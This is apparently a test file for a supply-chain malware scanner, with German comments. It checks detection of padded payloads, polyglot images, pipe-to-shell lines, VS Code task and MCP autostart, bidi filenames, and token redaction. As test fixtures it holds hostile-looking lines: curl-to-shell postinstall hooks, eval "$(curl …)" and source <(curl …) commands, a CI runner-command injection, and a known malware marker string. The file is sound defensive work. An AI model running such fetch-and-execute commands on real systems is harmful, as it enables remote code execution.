// Regressionstests zum Lauf „Restposten“ vom 27.12.2026: kleine Funde der Fehlerjagd und offene Punkte.
// Alle Inhalte sind Attrappen, Adressen liegen unter .example oder .invalid.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync, spawnSync } from 'node:child_process';
import { mkdtempSync, mkdirSync, writeFileSync, readFileSync, rmSync, cpSync, symlinkSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { pruefeDateien } from '../lib/regeln/index.mjs';
import { abschluss } from '../lib/pruefung.mjs';
import { ladeKonfig } from '../lib/konfig/schema.mjs';
import { wendeKonfigAn, wirksameKonfig } from '../lib/konfig/anwenden.mjs';
import { lockerungen } from '../lib/konfig/aenderung.mjs';
import { befund } from '../lib/befund.mjs';
import { toConsole } from '../lib/bericht/konsole.mjs';
import { toMarkdown } from '../lib/bericht/markdown.mjs';
import { toSarif } from '../lib/bericht/sarif.mjs';
import { toJson } from '../lib/bericht/json.mjs';
import { ladeKorpus, KORPUS_STANDARD } from '../lib/selbsttest/korpus.mjs';
import { schwaerze } from '../lib/regeln/lieferkette.mjs';
import { gitUmgebung } from '../lib/git.mjs';
import { datei, fuellung, pseudoBlob } from './hilfen.mjs';

const CLI = fileURLToPath(new URL('../bin/schleuse.mjs', import.meta.url));
const konfig = (o) => { const r = ladeKonfig(JSON.stringify({ version: 1, ...o })); assert.ok(r.konfig, JSON.stringify(r.fehler)); return r.konfig; };
const schluss = (r, k) => abschluss(r, { konfig: k, konfigBefunde: [], meta: { ziel: 'test', dateien: r.geprueft } });
const mitOrdner = async (fn) => { const d = mkdtempSync(path.join(os.tmpdir(), 'schleuse-r-')); try { return await fn(d); } finally { rmSync(d, { recursive: true, force: true }); } };
const ENV = { ...gitUmgebung(), GIT_ALLOW_PROTOCOL: 'file', GIT_AUTHOR_NAME: 't', GIT_AUTHOR_EMAIL: 't@example.invalid', GIT_COMMITTER_NAME: 't', GIT_COMMITTER_EMAIL: 't@example.invalid' };
delete ENV.GIT_NO_LAZY_FETCH;
const g = (cwd, ...args) => execFileSync('git', args, { cwd, env: ENV, stdio: ['ignore', 'pipe', 'pipe'] }).toString();
const cli = (cwd, args, env = {}) => { const { GITHUB_ACTIONS, ...rest } = process.env; return spawnSync(process.execPath, [CLI, ...args], { cwd, encoding: 'utf8', env: { ...rest, ...env } }); };

const BIDI = '\u202a';

test('Befunde: Dateien, die erst gesäubert gleich heißen, bleiben getrennt; eine Ausnahme trifft nur die genannte', async () => {
  const k = konfig({ exceptions: [{ path: 'test/fixtures/**', rule: 'appended/global-tag', reason: 'Attrappen für den Test' }] });
  const inhalt = ["global['!']='8-270-2';" + 'x'.repeat(320)];
  const [sauber, getarnt] = [datei('test/fixtures/a.js', inhalt), datei(`test/fix${BIDI}tures/a.js`, inhalt)];
  for (const liste of [[sauber, getarnt], [getarnt, sauber]]) {
    const r = schluss(await pruefeDateien(liste), k);
    const tag = r.befunde.filter((b) => b.regel === 'appended/global-tag');
    assert.equal(tag.length, 1);
    assert.equal(tag[0].unsauber, true);
    assert.equal(r.unterdrueckt.length, 1);
    for (const text of [toConsole(r), toMarkdown(r), JSON.stringify(toSarif(r)), JSON.stringify(toJson(r)), JSON.stringify(r)]) assert.ok(!text.includes(BIDI), 'kein Bericht enthält den rohen Namen');
  }
  // Ebenso bei Namen, die erst nach 300 Zeichen auseinandergehen; mehrere Treffer in einer Datei bleiben ein Befund.
  const lang = 'a/'.repeat(160);
  const r = await pruefeDateien([datei(`${lang}1.js`, [...inhalt, ...inhalt]), datei(`${lang}2.js`, inhalt)]);
  assert.equal(r.befunde.filter((b) => b.regel === 'appended/global-tag').length, 2);
});

test('Auszug und Grund enthalten keine Bidi-Zeichen', async () => {
  const r = await pruefeDateien([datei('eslint.config.mjs', [`global['!']='8-270-2'; // \u202eabc\u2066 \u200f\u061c`])]);
  assert.match(r.befunde[0].auszug, /abc/);
  assert.doesNotMatch(JSON.stringify(r.befunde), /[\u061c\u200e\u200f\u202a-\u202e\u2066-\u2069]/);
});

test('Befunde: Auch bei Namen über 300 Zeichen trifft eine Ausnahme nur die genannte Datei', async () => {
  const kurz = `test/fixtures/${'a/'.repeat(141)}b.js`; // genau 300 Zeichen
  const lang = `${kurz}x/c.js`; // gekürzt derselbe Anzeigename
  const k = konfig({ exceptions: [{ path: 'test/fixtures/**/b.js', rule: 'appended/global-tag', reason: 'Attrappen für den Test' }] });
  const inhalt = ["global['!']='8-270-2';" + 'x'.repeat(320)];
  for (const namen of [[kurz, lang], [lang, kurz]]) {
    const r = schluss(await pruefeDateien(namen.map((n) => datei(n, inhalt))), k);
    const tag = r.befunde.filter((b) => b.regel === 'appended/global-tag');
    assert.deepEqual([tag.length, tag[0]?.unsauber, r.unterdrueckt.length], [1, true, 1]);
  }
});

test('Details enthalten keine Bidi-Zeichen', async () => {
  const zeile = '{ "mcpServers": { "na\u202eme": { "command": "wer\u2066kzeug", "args": ["pro\u200fbe"] } } }';
  const r = await pruefeDateien([datei('.mcp.json', [zeile], { status: 'added' })]);
  assert.deepEqual(r.befunde.find((b) => b.regel === 'autostart/agent-config').details, ['MCP server name: werkzeug probe']);
});

test('Familien-Stufe hebt geschützte Regeln an, senkt sie aber nie; ihr Entfernen zählt als Lockerung', () => {
  const b = (regel, stufe) => befund({ regel, stufe, datei: 'x.ico', warum: 'w' });
  const mit = (stufe, liste) => wendeKonfigAn(liste, wirksameKonfig(konfig({ rules: { 'disguise/*': stufe } }))).befunde.map((x) => x.stufe);
  assert.deepEqual(mit('block', [b('disguise/magic-bytes', 'warn'), b('disguise/base64-block', 'warn')]), ['block', 'block']);
  for (const stufe of ['warn', 'info', 'off']) assert.deepEqual(mit(stufe, [b('disguise/magic-bytes', 'block'), b('disguise/magic-bytes', 'warn')]), ['block', 'warn'], stufe);
  const streng = konfig({ rules: { 'disguise/*': 'block' } });
  assert.ok(lockerungen(streng, null).includes('Rule disguise/magic-bytes: block → warn'));
  assert.deepEqual(lockerungen(null, streng), []);
  assert.ok(!lockerungen(null, konfig({ rules: { 'disguise/*': 'off' } })).some((z) => z.includes('magic-bytes')));
});

test('diff und scan nennen Submodule, die sie nicht lesen', async () => {
  await mitOrdner(async (d) => {
    g(d, 'init', '-q', '-b', 'main');
    writeFileSync(path.join(d, 'a.txt'), '1\n'); g(d, 'add', 'a.txt'); g(d, 'commit', '-qm', 'start');
    g(d, 'checkout', '-q', '-b', 'pr');
    // Auch wenn das geprüfte Repo Submodule selbst ausblendet.
    writeFileSync(path.join(d, '.gitmodules'), '[submodule "modul"]\n\tpath = modul\n\turl = https://git.example/modul\n\tignore = all\n');
    g(d, 'add', '.gitmodules'); g(d, 'config', 'submodule.modul.ignore', 'all'); g(d, 'config', 'diff.ignoreSubmodules', 'all'); g(d, 'config', 'diff.submodule', 'log');
    g(d, 'update-index', '--add', '--cacheinfo', `160000,${'1'.repeat(40)},modul`); g(d, 'commit', '-qm', 'modul');
    const diff = cli(d, ['diff', 'main..pr']);
    assert.equal(diff.status, 0, diff.stderr);
    assert.match(diff.stdout, /1 files checked/);
    assert.match(diff.stdout, /1 symlink\(s\)\/submodule\(s\) were not read/);
    const scan = cli(d, ['scan', '.']);
    assert.equal(scan.status, 0, scan.stderr);
    assert.match(scan.stdout, /1 submodule\(s\) were not read/);
    // Geänderter und entfernter Zeiger bringen die Zählung der Dateien nicht durcheinander.
    g(d, 'update-index', '--add', '--cacheinfo', `160000,${'2'.repeat(40)},modul`); g(d, 'commit', '-qm', 'neu');
    assert.match(cli(d, ['diff', 'HEAD~1..HEAD']).stdout, /1 symlink\(s\)\/submodule\(s\) were not read/);
    g(d, 'update-index', '--force-remove', 'modul'); g(d, 'commit', '-qm', 'weg');
    assert.equal(cli(d, ['diff', 'HEAD~1..HEAD']).status, 0);
  });
});

test('Flacher und partieller Klon: Die Meldung nennt den Befehl, der hilft, und er hilft', async () => {
  await mitOrdner(async (d) => {
    const quelle = path.join(d, 'quelle');
    g(d, 'init', '-q', '-b', 'main', quelle);
    g(quelle, 'config', 'uploadpack.allowFilter', 'true'); g(quelle, 'config', 'uploadpack.allowAnySHA1InWant', 'true');
    const commit = (name, inhalt) => { writeFileSync(path.join(quelle, name), inhalt); g(quelle, 'add', name); g(quelle, 'commit', '-qm', name); };
    commit('a.js', '1\n'); commit('a.js', '2\n');
    g(quelle, 'checkout', '-q', '-b', 'pr'); commit('b.js', '3\n');
    g(quelle, 'checkout', '-q', 'main'); commit('a.js', '4\n');

    const flach = path.join(d, 'flach');
    g(d, 'clone', '-q', '--depth', '1', '--no-single-branch', `file://${quelle}`, flach);
    const vorher = cli(flach, ['diff', '--base', 'origin/main', 'origin/pr']);
    assert.equal(vorher.status, 2);
    assert.match(vorher.stderr, /No common ancestor found\. .*git fetch --unshallow/);
    g(flach, 'fetch', '-q', '--unshallow');
    assert.equal(cli(flach, ['diff', '--base', 'origin/main', 'origin/pr']).status, 0);

    const teil = path.join(d, 'teil');
    g(d, 'clone', '-q', '--no-checkout', '--filter=blob:none', `file://${quelle}`, teil);
    for (const args of [['scan', '.'], ['diff', 'HEAD~1..HEAD']]) {
      const r = cli(teil, args);
      assert.equal(r.status, 2, args[0]);
      assert.match(r.stderr, /partial clone.*git fetch --refetch --no-filter/, args[0]);
    }
    g(teil, 'fetch', '-q', '--refetch', '--no-filter');
    for (const args of [['scan', '.'], ['diff', 'HEAD~1..HEAD']]) assert.equal(cli(teil, args).status, 0, args[0]);
  });
});

test('Selbsttest: Systemdateien von Finder und Explorer im Korpus stören nicht, anderes Fremdes schon', async () => {
  await mitOrdner(async (d) => {
    cpSync(path.join(KORPUS_STANDARD, 'gut', 'changelog'), path.join(d, 'gut', 'changelog'), { recursive: true });
    for (const n of ['.DS_Store', 'Thumbs.db', 'desktop.ini']) writeFileSync(path.join(d, 'gut', n), 'x');
    assert.deepEqual((await ladeKorpus(d)).map((f) => f.kennung), ['changelog']);
    writeFileSync(path.join(d, 'gut', 'notiz.txt'), 'x');
    await assert.rejects(ladeKorpus(d), /"notiz\.txt" is not a case folder/);
    rmSync(path.join(d, 'gut', 'notiz.txt')); rmSync(path.join(d, 'gut', '.DS_Store'));
    symlinkSync('changelog', path.join(d, 'gut', '.DS_Store'));
    await assert.rejects(ladeKorpus(d), /"\.DS_Store" is not a case folder/);
  });
});

test('Nicht schreibbarer Berichtspfad: Das Ergebnis steht trotzdem da, die anderen Berichte auch, Exit 2', async () => {
  await mitOrdner(async (d) => {
    writeFileSync(path.join(d, 'postcss.config.mjs'), 'export default {};' + fuellung(507) + pseudoBlob(3000) + 'fromCharCode(\n');
    const r = cli(d, ['files', 'postcss.config.mjs', '--json', 'fehlt/x.json', '--md', 'da.md']);
    assert.equal(r.status, 2);
    assert.match(r.stdout, /BLOCK.*appended\/padding/);
    assert.match(r.stderr, /Could not write --json fehlt\/x\.json: the folder does not exist/);
    assert.match(readFileSync(path.join(d, 'da.md'), 'utf8'), /appended\/padding/);
  });
});

test('.npmrc und .yarnrc: präparierte lange Zeilen kosten lineare Zeit, Zugangsdaten bleiben geschwärzt', async () => {
  const n = 200_000;
  const zeilen = ['a.'.repeat(n), 'token' + ' '.repeat(n), 'strict-ssl' + ' '.repeat(n) + 'x', 'registry' + ' '.repeat(n), '@a'.repeat(n), '://'.repeat(n), 'npmRegistryServer '.repeat(n / 10), "'".repeat(n), ' '.repeat(n) + 'x'];
  for (const name of ['.npmrc', '.yarnrc', '.yarnrc.yml']) for (const z of zeilen) {
    const von = process.cpuUsage();
    await pruefeDateien([datei(name, [z])]);
    const { user, system } = process.cpuUsage(von);
    assert.ok((user + system) / 1e6 < 5, `${name}, Zeile "${z.slice(0, 20).trim()}…": ${((user + system) / 1e6).toFixed(1)} s`);
  }
  assert.equal(schwaerze('x = https://nutzer:geheim@pakete.example/pfad?t=geheim'), 'x = https://***@pakete.example/pfad?***');
  assert.equal(schwaerze('//pakete.example/:_authToken = geheim'), '//pakete.example/:_authToken = ***');
  assert.equal(schwaerze('"npmAuthToken" : "geheim"'), '"npmAuthToken" : ***');
  assert.ok(!schwaerze(`${'sehr-langes-schema'.repeat(9)}://nutzer:geheim@pakete.example`).includes('geheim'));
  const tls = await pruefeDateien([datei('.npmrc', ['strict-ssl = false']), datei('.yarnrc', ['"strict-ssl" false'])]);
  assert.deepEqual(tls.befunde.map((b) => b.stufe), ['block', 'block']);
});

test('Schwelle padding wirkt auch unter 40', async () => {
  const zeile = (n) => 'export default {};' + fuellung(n) + pseudoBlob(300) + 'eval(';
  const stufen = async (n, padding) => (await pruefeDateien([datei('postcss.config.mjs', [zeile(n)])], { kontext: { schwellen: { padding } } })).befunde.filter((b) => b.regel === 'appended/padding').map((b) => b.stufe);
  assert.deepEqual(await stufen(25, 20), ['block']);
  assert.deepEqual(await stufen(39, 39), ['block']);
  assert.deepEqual(await stufen(19, 20), []);
  assert.deepEqual(await stufen(25, 120), []);
});

test('disguise/magic-bytes: GIF, MP3 und WebP, die zugleich Skript sind, auch mit Nullbytes im Kommentar', async () => {
  const pruefe = async (name, bytes) => (await pruefeDateien([{ filename: name, status: 'added', additions: 0, deletions: 0, sha: 'a'.repeat(40) }], { ladeBytes: async () => bytes })).befunde.map((b) => `${b.regel} ${b.stufe}`);
  const roh = (s) => Buffer.from(s, 'latin1');
  const rest = "\0\0\x80\0\0 */=1;console.log('platzhalter')";
  for (const [name, kopf] of [['a.gif', 'GIF89a/*'], ['a.gif', 'GIF87a//'], ['a.gif', 'GIF89a="'], ['a.mp3', 'ID3/*'], ['a.webp', 'RIFF=/*xWEBP'], ['a.webp', 'RIFF/**xWEBP']]) {
    assert.deepEqual(await pruefe(name, roh(kopf + rest)), ['disguise/magic-bytes block'], kopf);
  }
  // Echte Köpfe: auch Breite 61 (0x3d, „=“) und 47 (0x2f, „/“), ID3 v2.3, WebP mit gerader Größe.
  const gif = (b) => Buffer.concat([roh('GIF89a'), Buffer.from([b & 255, b >> 8, 10, 0, 0x80, 0, 0]), Buffer.alloc(40)]);
  for (const b of [1, 47, 61, 815, 2560, 3840, 7680]) assert.deepEqual(await pruefe('a.gif', gif(b)), [], `Breite ${b}`);
  assert.deepEqual(await pruefe('a.mp3', roh('ID3\x03\0\0\0\0\x0f\x76TIT2' + '\0'.repeat(20))), []);
  assert.deepEqual(await pruefe('a.webp', roh('RIFF<=\0\0WEBPVP8 ' + '\0'.repeat(20))), []);
});

test('CLI in einem Actions-Workflow: Text aus dem geprüften Code bildet keinen Runner-Befehl', async () => {
  await mitOrdner(async (d) => {
    writeFileSync(path.join(d, 'package.json'), '{ "scripts": {\n  "postinstall": "curl x | sh # ##[stop-commands]abc"\n} }\n');
    const in_ = cli(d, ['files', 'package.json'], { GITHUB_ACTIONS: 'true' });
    assert.equal(in_.status, 1);
    assert.ok(in_.stdout.includes('stop-commands]abc') && !in_.stdout.includes('##['));
    assert.ok(cli(d, ['files', 'package.json']).stdout.includes('##['), 'im eigenen Terminal bleibt der Text, wie er ist');
    const fehler = cli(d, ['files', 'x##[error]y'], { GITHUB_ACTIONS: 'true' });
    assert.equal(fehler.status, 2);
    assert.ok(fehler.stderr.includes('error]y') && !fehler.stderr.includes('##['));
  });
});

test('autostart/pipe-to-shell: eval "$(curl …)" und source <(curl …)', async () => {
  const stufe = async (name, zeile) => (await pruefeDateien([datei(name, [zeile])])).befunde.filter((b) => /pipe-to-shell|npm-lifecycle/.test(b.regel)).map((b) => b.stufe);
  const url = 'https://pakete.example/x';
  for (const z of [`eval "$(curl -fsSL ${url})"`, `eval $(wget -qO- ${url})`, `eval \`curl ${url}\``, `source <(curl -s ${url})`, `. <(curl -s ${url})`, `cd a && . <( curl ${url} )`]) {
    assert.deepEqual(await stufe('tools/setup.sh', z), ['warn'], z);
    assert.deepEqual(await stufe('docs/setup.md', z), ['info'], z);
  }
  assert.ok((await stufe('package.json', `    "postinstall": ". <(curl -s ${url})"`)).includes('block'));
  for (const z of ['eval "$(ssh-agent -s)" # nicht curl', `VERSION=$(curl -s ${url})`, `diff <(curl -s ${url}) alt.txt`, `source ./env.sh && curl ${url}`]) assert.deepEqual(await stufe('tools/setup.sh', z), [], z);
  // Präparierte Zeile: lineare Zeit.
  const von = process.cpuUsage();
  for (const s of ['eval ', '. <( ', 'source <(', 'curl eval "$( ']) await stufe('a.sh', 'curl ' + s.repeat(200_000));
  const { user, system } = process.cpuUsage(von);
  assert.ok((user + system) / 1e6 < 10, `${(user + system) / 1e6} s`);
});

test('tasks.json als Symlink: warn über die API, in diff und in scan', async () => {
  const T = 'autostart/vscode-task';
  const ueberApi = async (zeilen, status = 'added') => (await pruefeDateien([datei('.vscode/tasks.json', zeilen, { status })], { ladeBytes: async () => Buffer.from(zeilen.join('\n')) })).befunde.filter((b) => b.regel === T).map((b) => b.stufe);
  assert.deepEqual(await ueberApi(['../docs/beispiel.json']), ['warn']);
  assert.deepEqual(await ueberApi(['../docs/beispiel.json'], 'modified'), ['warn']);
  for (const harmlos of [['{ "version": "2.0.0", "tasks": [] }'], [''], ['// noch leer'], ['[]']]) assert.deepEqual(await ueberApi(harmlos), [], harmlos[0]);
  await mitOrdner(async (d) => {
    g(d, 'init', '-q', '-b', 'main');
    writeFileSync(path.join(d, 'a.txt'), '1\n'); g(d, 'add', 'a.txt'); g(d, 'commit', '-qm', 'start');
    g(d, 'checkout', '-q', '-b', 'pr');
    mkdirSync(path.join(d, '.vscode')); symlinkSync('../a.txt', path.join(d, '.vscode/tasks.json'));
    g(d, 'add', '.vscode/tasks.json'); g(d, 'commit', '-qm', 'link');
    for (const args of [['diff', 'main..pr'], ['scan', '.']]) assert.match(cli(d, args).stdout, /WARN +autostart\/vscode-task +\.vscode\/tasks\.json/, args[0]);
  });
});
